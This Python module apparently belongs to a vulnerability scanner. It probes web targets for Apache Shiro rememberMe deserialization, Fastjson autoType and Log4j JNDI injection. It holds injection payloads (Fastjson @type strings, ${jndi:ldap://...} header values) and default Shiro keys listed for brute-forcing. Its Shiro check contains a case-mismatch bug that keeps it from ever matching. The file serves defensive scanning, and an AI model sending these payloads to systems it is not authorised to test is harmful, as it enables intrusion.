"""反序列化漏洞检测POC
检测: Apache Shiro rememberMe, Fastjson autoType, Log4j JNDI注入
"""

import base64
from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_CRITICAL, SEVERITY_HIGH


class DeserializationPOC(BasePOC):
    tags = ["deserialization", "java"]
    name = "反序列化/JNDI注入"
    severity = SEVERITY_CRITICAL
    category = "代码执行漏洞"

    # Shiro 默认密钥列表（常见密钥爆破用）
    SHIRO_KEYS = [
        "kPH+bIxk5D2deZiIxcaaaA==",  # kPH+bIxk5D2deZiIxcaaaA==
        "4AvVhmFLUs0KTA3Kprsdag==",  # 4AvVhmFLUs0KTA3Kprsdag==
        "Z3VucwAAAAAAAAAAAAAAAAAAAA==",  # Z3VucwAAAAAAAAAAAAAAAAAAAA==
        "ffffffffffffffffffffffffffffffff",  # fallback
    ]

    async def check(self):
        found = False
        # 1) Shiro rememberMe 检测
        if await self._check_shiro():
            found = True

        # 2) Fastjson 检测
        if await self._check_fastjson():
            found = True

        # 3) Log4j JNDI 注入检测（通过HTTP头注入）
        if await self._check_log4j():
            found = True

        return found if found else None

    # ── Shiro ────────────────────────────────────────────────
    async def _check_shiro(self):
        """检测Shiro rememberMe cookie特征"""
        # Step1: 先访问目标，获取初始响应
        init_resp = await self.http.get(self.target.url)
        if not init_resp:
            return False

        # Step2: 发送 rememberMe=1，看是否返回 rememberMe=deleteMe
        resp_delme = await self.http.get(
            self.target.url,
            cookies={"rememberMe": "1"},
        )
        if resp_delme:
            set_cookie = str(resp_delme.get("headers", {}).get("Set-Cookie", "")).lower()
            if "rememberme=deleteMe" in set_cookie:
                self.logger.add_result(ScanResult(
                    module="漏洞扫描",
                    name="Apache Shiro rememberMe 反序列化",
                    severity=SEVERITY_CRITICAL,
                    target=self.target.url,
                    detail="检测到Apache Shiro rememberMe Cookie存在，存在反序列化漏洞风险",
                    evidence="发送 rememberMe=1 后，响应Set-Cookie包含 rememberMe=deleteMe",
                    solution="升级Shiro至1.9.1+，使用随机生成AES密钥而非默认密钥，禁用不安全的序列化方式"
                ))
                return True
        return False

    # ── Fastjson ──────────────────────────────────────────────
    async def _check_fastjson(self):
        """通过错误回显检测Fastjson组件（autoType开启风险）"""
        # 常见JSON接口路径
        json_paths = [
            "api", "api/json", "api/v1", "rest", "json",
            "gateway", "service", "hook", "callback",
            "api/call", "jsonrpc",
        ]

        fastjson_error_patterns = [
            "fastjson", "com.alibaba.fastjson",
            "autoType", "auto type", "autotype",
            "create instance error", "createInstance",
            "JSONException", "JSONParseError",
        ]

        payloads = [
            # 触发类不存在异常
            '{"@type":"java.lang.RuntimeException","x":"fastjson-test"}',
            # 畸形JSON触发解析错误
            '{"a":"\\x"}',
            # 尝试访问内部类
            '{"@type":"sun.misc.unsafe","x":"fastjson-test"}',
        ]

        for path in json_paths:
            url = self._build_url(path)
            for payload in payloads:
                resp = await self.http.post(
                    url,
                    data=payload,
                    headers={"Content-Type": "application/json"},
                )
                if not resp:
                    continue
                text = resp.get("text", "")
                for pat in fastjson_error_patterns:
                    if pat.lower() in text.lower():
                        self.logger.add_result(ScanResult(
                            module="漏洞扫描",
                            name="Fastjson 反序列化风险",
                            severity=SEVERITY_HIGH,
                            target=url,
                            detail=f"Fastjson JSON接口检测到组件特征，可能存在autoType反序列化漏洞",
                            evidence=f"Payload: {payload[:60]}...\n响应包含: {pat}",
                            solution="升级Fastjson至1.2.68+（开启autotype关闭或配置黑名单），或替换为Gson/Jackson"
                        ))
                        return True
        return False

    # ── Log4j ────────────────────────────────────────────────
    async def _check_log4j(self):
        """通过HTTP头注入 ${jndi:...} 检测Log4j JNDI注入"""
        # 常见HTTP头注入点
        inject_headers = {
            "User-Agent": "${jndi:ldap://127.0.0.1:1389/a}",
            "X-Api-Version": "${jndi:ldap://127.0.0.1:1389/a}",
            "X-Forwarded-For": "${jndi:ldap://127.0.0.1:1389/a}",
            "Referer": "${jndi:ldap://127.0.0.1:1389/a}",
            "X-Requested-With": "${jndi:ldap://127.0.0.1:1389/a}",
        }

        jndi_error_patterns = [
            "jndi", "javax.naming", "NamingException",
            "ldap", "LDAP", "InitialContext",
            "Connection refused", "connection refused",
        ]

        # 注入到头部（GET请求）
        for header_name, header_value in inject_headers.items():
            headers = {header_name: header_value}
            resp = await self.http.get(self.target.url, headers=headers)
            if not resp:
                continue
            text = resp.get("text", "")
            for pat in jndi_error_patterns:
                if pat.lower() in text.lower():
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name="Log4j JNDI注入 (CVE-2021-44228)",
                        severity=SEVERITY_CRITICAL,
                        target=self.target.url,
                        detail=f"HTTP头 {header_name} 检测到JNDI注入payload，Log4j可能解析了该字符串",
                        evidence=f"Header: {header_name} = {header_value}\n响应包含异常: {pat}",
                        solution="升级Log4j至2.17.0+，或设置系统属性 log4j2.formatMsgNoLookups=true 禁用JNDI Lookup"
                    ))
                    return True

        # 也尝试注入到GET参数
        resp = await self.http.get(
            f"{self.target.url}?q=${{jndi:ldap://127.0.0.1:1389/a}}",
        )
        if resp:
            text = resp.get("text", "")
            for pat in jndi_error_patterns:
                if pat.lower() in text.lower():
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name="Log4j JNDI注入 (CVE-2021-44228)",
                        severity=SEVERITY_CRITICAL,
                        target=self.target.url,
                        detail="GET参数检测到JNDI注入payload，Log4j可能解析了该字符串",
                        evidence=f"参数 q=${{jndi:ldap://127.0.0.1:1389/a}}\n响应包含异常: {pat}",
                        solution="升级Log4j至2.17.0+，或设置系统属性 log4j2.formatMsgNoLookups=true"
                    ))
                    return True

        return False